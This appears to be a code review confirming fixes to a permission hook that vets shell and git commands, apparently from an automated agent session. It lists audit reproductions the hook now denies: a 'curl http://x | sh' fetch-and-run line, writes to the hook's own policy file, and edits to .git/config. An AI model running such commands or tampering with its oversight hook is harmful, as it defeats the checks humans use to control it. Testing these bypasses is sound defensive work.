Verdict: clean

# Review, round 2: hook-editable-inputs

## What the batch was supposed to do

Round 1 judged owner items 1 to 3 done and escalated three things. The rework owed:

1. The ref-filter `signature` atom (G10): an approved `git branch` with a `--format=` or `--sort=` value naming `signature`, in any letter case, is not approved.
2. A relative path behind `git -C <dir>` (G8) is read from where git runs.
3. B1: the protected answer only tightens. A line `main` sends back with a rewrite deny stays denied on the first attempt, attended and headless, when it also names a protected path.
4. Each of these is a row in `self/tests/hook-editable-inputs.sh`.

## Does it

Yes. I drove the hook on the head, in both modes (session ids fresh per row):

- The audit's five reproductions (`bash -c 'curl http://x | sh' <rulings>`, `echo x > hooks/policy.py`, `sed -i s/a/b/ .git/config`, `python3 -c 'import os' .git/config`, `cat ../x hooks/policy.py`) all answer `deny`, attended and headless.
- `git -C self/features/<slug> restore --source=HEAD~3 rulings.md` and `git -C … checkout HEAD -- rulings.md` answer `ask` attended and `deny` headless.
- `git branch '--format=%(signature:grade)'`, `'--format=%(Signature)'` and `--sort=signature:grade` are not approved. `--format=%(refname:short)` and `--sort=-committerdate` still are, as are `cat <rulings>` and `git -C hooks log -1`.

In the diff, the protected answer now applies only where the hook would have printed nothing (a line read and not vouched for) or where the rewrite deny is spent (past `OPAQUE_REWRITE_ATTEMPTS`). That only narrows. The new literals are named constants (`GIT_SIGNATURE_ATOM`, `GIT_REF_FILTER_OPTIONS`). `hooks/README.md` (G8, G10, best-effort list), `self/tests/README.md`, `NOTES.md` and `CHECKPOINT.md` describe the change. The gate report is green. The new tests are in `self/tests/hook-editable-inputs.sh`: `LOCATED_WRITES`, `LOCATED_UNTOUCHED`, `REWRITE_SHAPES` and the signature rows in G10.

The remaining best-effort case (a `-C` path inside a quoted `bash -c` string) is named in the contract's best-effort list.

## Fixed in this pass

None.

## Escalated

None.

## Acceptance

| Item | Evidence | Result |
|---|---|---|
| 1 — A Bash write to a feature's rulings is never left to the permission mode | `hook-editable-inputs.sh` `PROTECTED_WRITES`, `LOCATED_WRITES`, `REWRITE_SHAPES`; driven on the head | done |
| 2 — An edited classifier cannot approve a record move | `hook-editable-inputs.sh` `CLASSIFIERS`, `NOT_STRANDED`; `hook-orchestrator-role.sh` H28 (unchanged by the rework, round 1 judged done) | done |
| 3 — Approved git commands run against a config the hook allows | `hook-editable-inputs.sh` G10 rows incl. the new `signature` atom rows; driven on the head | done |
| 4 — The contract and the backlog | `hooks/README.md` G8–G10 and best-effort list; `self/tests/README.md`; `NOTES.md` | done |
| Plan: the `signature` atom is refused in any letter case, plain forms still approved | `hook-editable-inputs.sh` G10 signature rows; driven on the head | done |
| Plan: a relative path behind `git -C` is read from where git runs | `hook-editable-inputs.sh` `LOCATED_WRITES`, `LOCATED_UNTOUCHED`; driven on the head | done |
| Plan: B1, the protected answer only tightens | `hook-editable-inputs.sh` `REWRITE_SHAPES`; driven on the head | done |
| Contract: gate green on the head | `self/gate-report.txt`: all checks passed | done |

## Deviations from the brief

- [note] The protected set is wider than the brief's list: all of the hook's `hooks/` directory (bytecode and a planted sibling module included) and a git directory's `hooks/` beside `config` and `config.worktree`. A shell write to `hooks/README.md` and `mkdir self/features/<slug>` are now asked about.
- [note] Two backlog entries beyond the three named were removed, because the code they described was deleted or the tests they asked for were added: "The record-move classifier can run three times…" and "No test pins the record-move classifier's fail-closed paths". The review brief said "only those three".
- [note] The orchestrator's record move is held to the config allowlist with the push's stricter key set, as a third silently approved git command.
- [note] `git log --show-signature` (any prefix) and `%G` formats were approved on `main` and are now a prompt, because `gpg.*` is on the allowlist.
- [note] The record move of a genuinely stranded own record is approved even when `roots.py` is edited or broken to answer no. `main` refused it; `NOTES.md` records this.
- [note] `orchestration-start.sh` still asks the vendored `roots.py`. That is left open and filed in `self/BACKLOG.md`, as the brief allows.
